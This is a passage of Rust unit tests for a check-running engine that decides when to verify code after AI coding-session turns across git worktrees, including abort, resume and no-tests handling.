        let _ = engine.run(proj.path(), None, false).unwrap();
        let _ = engine.run(proj.path(), None, false).unwrap();
        viewer.join().unwrap();

        let done = wait_done(&engine, proj.path());
        assert_eq!(done.overall, "passed");
        assert!(host.views_from_callbacks.load(Ordering::SeqCst) > 0);
        *host.engine.lock().unwrap() = None;
    }

    struct SessionsHost {
        slots_taken: AtomicUsize,
        slots_released: AtomicUsize,
        sessions: Mutex<Vec<SessionEntry>>,
    }

    impl SessionsHost {
        fn new(sessions: Vec<SessionEntry>) -> Self {
            Self {
                slots_taken: AtomicUsize::new(0),
                slots_released: AtomicUsize::new(0),
                sessions: Mutex::new(sessions),
            }
        }
    }

    impl Host for SessionsHost {
        fn try_take_slot(&self, _id: &str, _owner: &str) -> Result<(), crate::heavy::Reason> {
            self.slots_taken.fetch_add(1, Ordering::SeqCst);
            Ok(())
        }
        fn release_slot(&self, _id: &str) {
            self.slots_released.fetch_add(1, Ordering::SeqCst);
        }
        fn changed(&self, _cwd: &str) {}
        fn sessions(&self) -> Vec<SessionEntry> {
            self.sessions.lock().unwrap().clone()
        }
    }

    fn wait_done_session(engine: &ProofEngine, cwd: &Path, session: Option<&str>) -> ProofView {
        let deadline = std::time::Instant::now() + Duration::from_secs(10);
        loop {
            let v = engine.view_for_session(cwd, None, session);
            if v.overall != "running" {
                return v;
            }
            assert!(std::time::Instant::now() < deadline, "proof run did not finish");
            std::thread::sleep(Duration::from_millis(25));
        }
    }

    #[test]
    fn untouched_dirty_conversation_folder_does_not_run_checks_even_without_baseline() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        let support = tempfile::tempdir().unwrap();
        // Dirty repo with an unborn branch, untracked files, and a failing test command.
        git(root, &["init", "-q", "-b", "main"]);
        make_project(root, "node -e \"process.exit(1)\"");
        std::fs::write(root.join("untracked.txt"), "skeleton\n").unwrap();

        let host = Arc::new(FakeHost::new());
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), host.clone()));
        let id = engine.view(root, None).discovered[0].id.clone();
        engine.confirm(root, &[id]).unwrap();

        // 1. Normal turn with no edits -> must not run checks.
        engine.on_turn_start(root, "lead");
        engine.on_turn_end(root, "lead", false, false);
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 0);
        let v1 = engine.view_for_session(root, None, Some("lead"));
        assert_eq!(v1.overall, "notRun");
        assert!(v1.run.is_none());

        // 2. Turn end WITHOUT prior turn_start (missing baseline) in a dirty folder -> must NOT
        //    fall back to `now.dirty` and show a red failure on untouched code.
        engine.on_turn_end(root, "missed-start", false, false);
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 0);
        assert_eq!(engine.view(root, None).overall, "notRun");

        // 3. Stateless terminal turn (e.g. Codex `.turn`): first observation seeds baseline without
        //    running on pre-existing dirty files; only a real edit afterwards triggers checks.
        engine.on_stateless_turn_end(root, "codex-term");
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 0);
        engine.on_stateless_turn_end(root, "codex-term");
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 0);
        std::fs::write(root.join("index.js"), "console.log('edited');\n").unwrap();
        engine.on_stateless_turn_end(root, "codex-term");
        let after = wait_done(&engine, root);
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 1);
        assert_eq!(after.overall, "failed");
    }

    #[test]
    fn turn_editing_another_worktree_checks_that_worktree_and_reports_place_label() {
        let base = tempfile::tempdir().unwrap();
        let main_wt = base.path().join("repo");
        let feat_wt = base.path().join("repo-worktrees/feat-work");
        let support = tempfile::tempdir().unwrap();
        let marker = support.path().join("wt-ran.txt");

        std::fs::create_dir_all(&main_wt).unwrap();
        make_project(&main_wt, &format!("echo wt-ok > {}", quoted(&marker)));
        std::fs::write(main_wt.join("app.test.js"), "test('works', () => expect(1).toBe(1));\n").unwrap();
        git(&main_wt, &["init", "-q", "-b", "main"]);
        git(&main_wt, &["add", "."]);
        git(&main_wt, &["commit", "-q", "-m", "init"]);
        git(&main_wt, &["worktree", "add", "-q", "-b", "feat/work", feat_wt.to_str().unwrap()]);

        // Turn main_wt into an orphan skeleton without commits and with untracked failing package.json.
        git(&main_wt, &["checkout", "-q", "--orphan", "skeleton"]);
        git(&main_wt, &["rm", "-q", "-rf", "--cached", "."]);
        make_project(&main_wt, "node -e \"console.error('No test files found, exiting with code 1'); process.exit(1)\"");

        let host = Arc::new(SessionsHost::new(vec![SessionEntry {
            slug: "lead".into(),
            cwd: main_wt.clone(),
            parent: None,
        }]));
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), host.clone()));

        // Confirm project once from feat_wt (shared across all worktrees).
        let id = engine.view(&feat_wt, None).discovered[0].id.clone();
        engine.confirm(&feat_wt, &[id]).unwrap();

        // Lead session sits in main_wt, edits a file in feat_wt, and leaves main_wt untouched.
        engine.on_turn_start(&main_wt, "lead");
        std::fs::write(feat_wt.join("index.js"), "console.log('from-worktree');\n").unwrap();
        engine.on_turn_touch("lead", &main_wt, &feat_wt.join("index.js"));
        engine.on_turn_end(&main_wt, "lead", false, false);

        let lead_view = wait_done_session(&engine, &main_wt, Some("lead"));
        assert!(marker.exists(), "checks must execute in the edited worktree");
        assert_eq!(lead_view.overall, "passed");
        assert_eq!(lead_view.cwd, canonical_key(&feat_wt));
        assert_eq!(lead_view.place_label.as_deref(), Some("feat/work"));

        // Untouched main_wt itself was never checked and has no red failure!
        let main_view = engine.view(&main_wt, None);
        assert_eq!(main_view.overall, "notRun");
        assert!(main_view.run.is_none());
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 1);

        // Sole active session editing feat_wt via shell (without explicit `on_turn_touch`) ALSO follows feat_wt,
        // and test-audit warning on disabling an existing test in feat_wt stays intact!
        engine.on_turn_start(&main_wt, "lead");
        std::fs::write(feat_wt.join("app.test.js"), "test.skip('works', () => expect(1).toBe(1));\n").unwrap();
        engine.on_turn_end(&main_wt, "lead", false, false);
        let audited = wait_done_session(&engine, &main_wt, Some("lead"));
        assert_eq!(audited.overall, "passed");
        assert_eq!(audited.cwd, canonical_key(&feat_wt));
        assert_eq!(audited.place_label.as_deref(), Some("feat/work"));
        assert!(
            !audited.test_audit.warnings.is_empty(),
            "test-audit warning must stay active when following a worktree"
        );
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 2);
    }

    #[test]
    fn does_not_attribute_another_sessions_worktree_changes_to_idle_conversation() {
        let base = tempfile::tempdir().unwrap();
        let main_wt = base.path().join("repo");
        let other_wt = base.path().join("repo-worktrees/other");
        let unowned_wt = base.path().join("repo-worktrees/unowned");
        let support = tempfile::tempdir().unwrap();

        std::fs::create_dir_all(&main_wt).unwrap();
        make_project(&main_wt, "echo ok");
        git(&main_wt, &["init", "-q", "-b", "main"]);
        git(&main_wt, &["add", "."]);
        git(&main_wt, &["commit", "-q", "-m", "init"]);
        git(&main_wt, &["worktree", "add", "-q", "-b", "feat/other", other_wt.to_str().unwrap()]);
        git(&main_wt, &["worktree", "add", "-q", "-b", "feat/unowned", unowned_wt.to_str().unwrap()]);

        let host = Arc::new(SessionsHost::new(vec![
            SessionEntry { slug: "lead".into(), cwd: main_wt.clone(), parent: None },
            SessionEntry { slug: "peer".into(), cwd: other_wt.clone(), parent: None },
        ]));
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), host.clone()));
        let id = engine.view(&main_wt, None).discovered[0].id.clone();
        engine.confirm(&main_wt, &[id]).unwrap();

        // Both unrelated sessions start turns concurrently.
        engine.on_turn_start(&main_wt, "lead");
        engine.on_turn_start(&other_wt, "peer");

        // `peer` edits its own worktree AND an unowned worktree changes concurrently without `lead` touching it.
        std::fs::write(other_wt.join("index.js"), "console.log('peer-edit');\n").unwrap();
        std::fs::write(unowned_wt.join("index.js"), "console.log('external-edit');\n").unwrap();

        // `lead` finishes without editing anything -> must NOT claim `other_wt` or ambiguous `unowned_wt`.
        engine.on_turn_end(&main_wt, "lead", false, false);
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 0);
        let lead_view = engine.view_for_session(&main_wt, None, Some("lead"));
        assert_eq!(lead_view.overall, "notRun");
        assert_eq!(lead_view.cwd, canonical_key(&main_wt));
        assert!(lead_view.place_label.is_none());

        // `peer` finishes its own turn -> runs checks in `other_wt` only.
        engine.on_turn_end(&other_wt, "peer", false, false);
        let peer_view = wait_done_session(&engine, &other_wt, Some("peer"));
        assert_eq!(peer_view.overall, "passed");
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 1);

        // `lead` still must not inherit unrelated `peer`'s result.
        let lead_after = engine.view_for_session(&main_wt, None, Some("lead"));
        assert_eq!(lead_after.overall, "notRun");
        assert!(lead_after.place_label.is_none());
    }

    #[test]
    fn manager_does_not_repeat_checks_already_run_by_subsession() {
        let base = tempfile::tempdir().unwrap();
        let main_wt = base.path().join("repo");
        let child_wt = base.path().join("repo-worktrees/child");
        let support = tempfile::tempdir().unwrap();
        let counter = support.path().join("runs.log");

        std::fs::create_dir_all(&main_wt).unwrap();
        make_project(&main_wt, &format!("echo ran >> {}", quoted(&counter)));
        git(&main_wt, &["init", "-q", "-b", "main"]);
        git(&main_wt, &["add", "."]);
        git(&main_wt, &["commit", "-q", "-m", "init"]);
        git(&main_wt, &["worktree", "add", "-q", "-b", "feat/child", child_wt.to_str().unwrap()]);

        let host = Arc::new(SessionsHost::new(vec![
            SessionEntry { slug: "lead".into(), cwd: main_wt.clone(), parent: None },
            SessionEntry { slug: "child".into(), cwd: child_wt.clone(), parent: Some("lead".into()) },
        ]));
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), host.clone()));
        let id = engine.view(&main_wt, None).discovered[0].id.clone();
        engine.confirm(&main_wt, &[id]).unwrap();

        // 1. Manager starts turn, sub-session edits child_wt, commits, and finishes -> checks run once.
        engine.on_turn_start(&main_wt, "lead");
        engine.on_turn_start(&child_wt, "child");
        std::fs::write(child_wt.join("index.js"), "console.log('child-work');\n").unwrap();
        git(&child_wt, &["add", "index.js"]);
        git(&child_wt, &["commit", "-q", "-m", "child commit"]);
        engine.on_turn_end(&child_wt, "child", false, false);
        let child_done = wait_done_session(&engine, &child_wt, Some("child"));
        assert_eq!(child_done.overall, "passed");
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 1);

        // 2. Manager finishes turn -> points to child_wt with place label, and does NOT re-run checks!
        engine.on_turn_end(&main_wt, "lead", false, false);
        let lead_done = wait_done_session(&engine, &main_wt, Some("lead"));
        assert_eq!(lead_done.overall, "passed");
        assert_eq!(lead_done.cwd, canonical_key(&child_wt));
        assert_eq!(lead_done.place_label.as_deref(), Some("feat/child"));
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 1, "manager must not repeat child's checks");

        // 3. Manager fast-forwards main_wt to the exact same commit already verified by child -> still no re-run!
        engine.on_turn_start(&main_wt, "lead");
        git(&main_wt, &["merge", "-q", "--ff-only", "feat/child"]);
        engine.on_turn_end(&main_wt, "lead", false, false);
        let lead_merged = wait_done_session(&engine, &main_wt, Some("lead"));
        assert_eq!(lead_merged.overall, "passed");
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 1, "identical code state after ff-merge must reuse child's proof");
        let lines = std::fs::read_to_string(&counter).unwrap();
        assert_eq!(lines.lines().count(), 1, "check command must have executed exactly once");
    }

    #[test]
    fn a_manager_that_only_gave_work_away_changed_nothing_itself() {
        let dir = tempfile::tempdir().unwrap();
        let support = tempfile::tempdir().unwrap();
        let main_wt = dir.path().join("main");
        std::fs::create_dir_all(&main_wt).unwrap();
        make_project(&main_wt, "exit 0");
        git(&main_wt, &["init", "-q", "-b", "main"]);
        git(&main_wt, &["add", "."]);
        git(&main_wt, &["commit", "-q", "-m", "init"]);
        git(&main_wt, &["branch", "release"]);
        std::fs::write(main_wt.join("b.txt"), "b").unwrap();
        git(&main_wt, &["add", "."]);
        git(&main_wt, &["commit", "-q", "-m", "second"]);
        let worktree = |name: &str, from: &str| {
            let path = dir.path().join(name);
            git(&main_wt, &["worktree", "add", "-q", "-b", &format!("wf/{name}"), path.to_str().unwrap(), from]);
            path
        };
        let lead = SessionEntry { slug: "lead".into(), cwd: main_wt.clone(), parent: None };
        let host = Arc::new(SessionsHost::new(vec![lead]));
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), host.clone()));
        let turn = |work: &dyn Fn()| {
            engine.on_turn_start(&main_wt, "lead");
            work();
            engine.on_turn_end(&main_wt, "lead", false, false);
            engine.view_for_session(&main_wt, None, Some("lead")).turn_changed
        };

        // Only a worktree, also one that starts from another branch.
        assert!(!turn(&|| engine.on_turn_touch("lead", &main_wt, &worktree("a", "main"))));
        assert!(!turn(&|| engine.on_turn_touch("lead", &main_wt, &worktree("b", "release"))));
        // A session in a new worktree that already writes, and a task for one that is there.
        let kid = dir.path().join("kid");
        assert!(!turn(&|| {
            engine.on_turn_touch("lead", &main_wt, &worktree("kid", "main"));
            host.sessions.lock().unwrap().push(SessionEntry { slug: "kid".into(), cwd: kid.clone(), parent: Some("lead".into()) });
            std::fs::write(kid.join("index.js"), "console.log('kid');\n").unwrap();
        }));
        assert!(!turn(&|| std::fs::write(kid.join("index.js"), "console.log('more');\n").unwrap()));

        // Its own work still counts: in another worktree, committed in a new one, and in its own folder.
        assert!(turn(&|| std::fs::write(dir.path().join("a/index.js"), "console.log('lead');\n").unwrap()));
        assert!(turn(&|| {
            let path = worktree("c", "main");
            std::fs::write(path.join("c.txt"), "c").unwrap();
            git(&path, &["add", "."]);
            git(&path, &["commit", "-q", "-m", "third"]);
        }));
        assert!(turn(&|| std::fs::write(main_wt.join("index.js"), "console.log('main');\n").unwrap()));
    }

    #[test]
    fn a_missing_program_could_not_be_checked_and_did_not_fail() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        let support = tempfile::tempdir().unwrap();
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), Arc::new(FakeHost::new())));
        make_project(root, "desk-no-such-program --check");
        let id = engine.view(root, None).discovered[0].id.clone();
        engine.confirm(root, &[id]).unwrap();
        engine.run(root, None, false).unwrap();
        let view = wait_done(&engine, root);
        let run = view.run.as_ref().unwrap();
        assert_eq!((view.overall, run.checks[0].status), ("notRun", CheckStatus::NotRun), "{}", run.checks[0].output);
        assert_eq!(run.checks[0].not_run_reason, Some(NotRunReason::ToolMissing));
        assert!(!reusable_cross_worktree_run(run, &view.confirmed), "another worktree can have the program");
    }

    #[test]
    fn no_tests_found_is_distinct_state_and_real_failure_stays_failed() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        let support = tempfile::tempdir().unwrap();
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), Arc::new(FakeHost::new())));

        // 1. Vitest "No test files found, exiting with code 1" -> overall = "noTests" (not failed, not passed).
        make_project(
            root,
            "node -e \"console.log('RUN  v3.2.7'); console.error('No test files found, exiting with code 1'); process.exit(1)\"",
        );
        let id = engine.view(root, None).discovered[0].id.clone();
        engine.confirm(root, &[id.clone()]).unwrap();
        engine.run(root, None, false).unwrap();
        let no_tests = wait_done(&engine, root);
        assert_eq!(no_tests.overall, "noTests");
        let check = &no_tests.run.as_ref().unwrap().checks[0];
        assert_eq!(check.status, CheckStatus::NotRun);
        assert_eq!(check.not_run_reason, Some(NotRunReason::NoTests));

        // 2. Real failure that also mentions "No test files found" -> MUST stay "failed" (never hidden!).
        make_project(
            root,
            "node -e \"console.error('FAIL src/app.test.ts'); console.error('AssertionError: No test files found, exiting with code 1'); process.exit(1)\"",
        );
        engine.run(root, None, true).unwrap();
        let failed = wait_done(&engine, root);
        assert_eq!(failed.overall, "failed");
        assert_eq!(failed.run.as_ref().unwrap().checks[0].status, CheckStatus::Failed);
    }

    #[test]
    fn aborted_by_new_message_resumes_after_no_edit_turn_without_repeating_passed_checks() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        let support = tempfile::tempdir().unwrap();
        let fast_log = support.path().join("fast.log");
        let slow_log = support.path().join("slow.log");
        let gate = support.path().join("slow-gate.txt");

        let fast_cmd = format!(
            "node -e \"require('fs').appendFileSync(process.argv[1], 'fast\\n')\" {}",
            quoted(&fast_log)
        );
        let slow_cmd = format!(
            "node -e \"const fs=require('fs'),g=process.argv[1],l=process.argv[2];const t=setInterval(()=>{{if(fs.existsSync(g)){{fs.appendFileSync(l,'slow\\n');clearInterval(t);process.exit(0);}}}},20);\" {} {}",
            quoted(&gate),
            quoted(&slow_log)
        );

        std::fs::write(
            root.join("package.json"),
            serde_json::json!({
                "name": "sample",
                "scripts": {
                    "typecheck": fast_cmd,
                    "test:slow": slow_cmd,
                }
            })
            .to_string(),
        )
        .unwrap();
        std::fs::write(root.join("index.js"), "console.log('v1');\n").unwrap();
        git(root, &["init", "-q", "-b", "main"]);
        git(root, &["add", "."]);
        git(root, &["commit", "-q", "-m", "init"]);

        let host = Arc::new(FakeHost::new());
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), host.clone()));
        let ids: Vec<String> = engine.view(root, None).discovered.into_iter().map(|d| d.id).collect();
        assert_eq!(ids.len(), 2);
        engine.confirm(root, &ids).unwrap();

        // Turn 1 edits code -> starts both checks (`typecheck` passes quickly, `test:slow` stays running).
        engine.on_turn_start(root, "sess-1");
        std::fs::write(root.join("index.js"), "console.log('v2');\n").unwrap();
        engine.on_turn_end(root, "sess-1", false, false);

        let deadline = std::time::Instant::now() + Duration::from_secs(10);
        loop {
            let v = engine.view(root, None);
            let fast_done = v.run.as_ref().is_some_and(|r| {
                r.checks.iter().any(|c| c.name.contains("typecheck") && c.status == CheckStatus::Passed)
                    && r.checks.iter().any(|c| c.name.contains("test:slow") && c.status == CheckStatus::Running)
            });
            if fast_done {
                break;
            }
            assert!(std::time::Instant::now() < deadline, "waiting for fast check to pass and slow check to run");
            std::thread::sleep(Duration::from_millis(20));
        }

        // Turn 2 starts (new message arrives) -> interrupts the running check with AbortReason::NewMessage.
        engine.on_turn_start(root, "sess-1");
        let aborted = wait_done(&engine, root);
        assert_eq!(aborted.overall, "aborted", "interrupted run must never look green");
        let aborted_run = aborted.run.as_ref().unwrap();
        assert_eq!(aborted_run.abort_reason, Some(AbortReason::NewMessage));
        assert!(aborted_run.checks.iter().any(|c| c.name.contains("typecheck") && c.status == CheckStatus::Passed));
        assert!(aborted_run.checks.iter().any(|c| c.name.contains("test:slow") && c.status == CheckStatus::Aborted));

        // Release the gate and end Turn 2 WITHOUT editing any files -> Desk must resume checking!
        std::fs::write(&gate, "go\n").unwrap();
        engine.on_turn_end(root, "sess-1", false, false);

        let resumed = wait_done(&engine, root);
        assert_eq!(resumed.overall, "passed", "Desk must finish checking after the follow-up turn even with no code edits");
        assert_eq!(resumed.run.as_ref().unwrap().abort_reason, None);
        assert!(engine.view_for_session(root, None, Some("sess-1")).turn_changed, "the proof is under the answer that let it end");
        // Also after Desk starts again, until the next answer that changes nothing.
        let again = Arc::new(ProofEngine::new(support.path().to_path_buf(), host.clone()));
        assert!(again.view_for_session(root, None, Some("sess-1")).turn_changed);
        again.on_turn_start(root, "sess-1");
        again.on_turn_end(root, "sess-1", false, false);
        let again = ProofEngine::new(support.path().to_path_buf(), host.clone());
        assert!(!again.view_for_session(root, None, Some("sess-1")).turn_changed);
        assert_eq!(
            std::fs::read_to_string(&fast_log).unwrap().lines().count(),
            1,
            "already-passed check must NOT be repeated for the exact same code state"
        );
        assert_eq!(
            std::fs::read_to_string(&slow_log).unwrap().lines().count(),
            1,
            "previously aborted check must execute and complete once"
        );
    }

    #[test]
    fn preexisting_untracked_config_dir_does_not_trigger_checks_after_restart() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        let support = tempfile::tempdir().unwrap();
        make_project(root, "echo should-not-run");
        git(root, &["init", "-q", "-b", "main"]);
        git(root, &["add", "."]);
        git(root, &["commit", "-q", "-m", "clean main"]);

        // Pre-existing untracked `.claude/` config directory sitting in clean repo.
        std::fs::create_dir_all(root.join(".claude")).unwrap();
        std::fs::write(root.join(".claude/settings.local.json"), "{\"permissions\":{}}\n").unwrap();

        // Confirm project checks before restart.
        let host1 = Arc::new(FakeHost::new());
        let engine1 = Arc::new(ProofEngine::new(support.path().to_path_buf(), host1));
        let id = engine1.view(root, None).discovered[0].id.clone();
        engine1.confirm(root, &[id]).unwrap();
        drop(engine1);

        // Simulate Desk restart: fresh ProofEngine with no in-memory turn baseline.
        let host2 = Arc::new(FakeHost::new());
        let engine2 = Arc::new(ProofEngine::new(support.path().to_path_buf(), host2.clone()));

        // 1. `on_turn_end` with no remembered start baseline (e.g. turn finished right after restart).
        engine2.on_turn_end(root, "sess-after-restart", false, false);
        assert_eq!(host2.slots_taken.load(Ordering::SeqCst), 0);
        assert_eq!(engine2.view(root, None).overall, "notRun");
        assert!(engine2.view(root, None).run.is_none());

        // 2. Full turn where `.claude/` already existed before the turn and nothing changed.
        engine2.on_turn_start(root, "sess-after-restart");
        engine2.on_turn_end(root, "sess-after-restart", false, false);
        assert_eq!(host2.slots_taken.load(Ordering::SeqCst), 0);
        assert_eq!(engine2.view(root, None).overall, "notRun");
    }
}
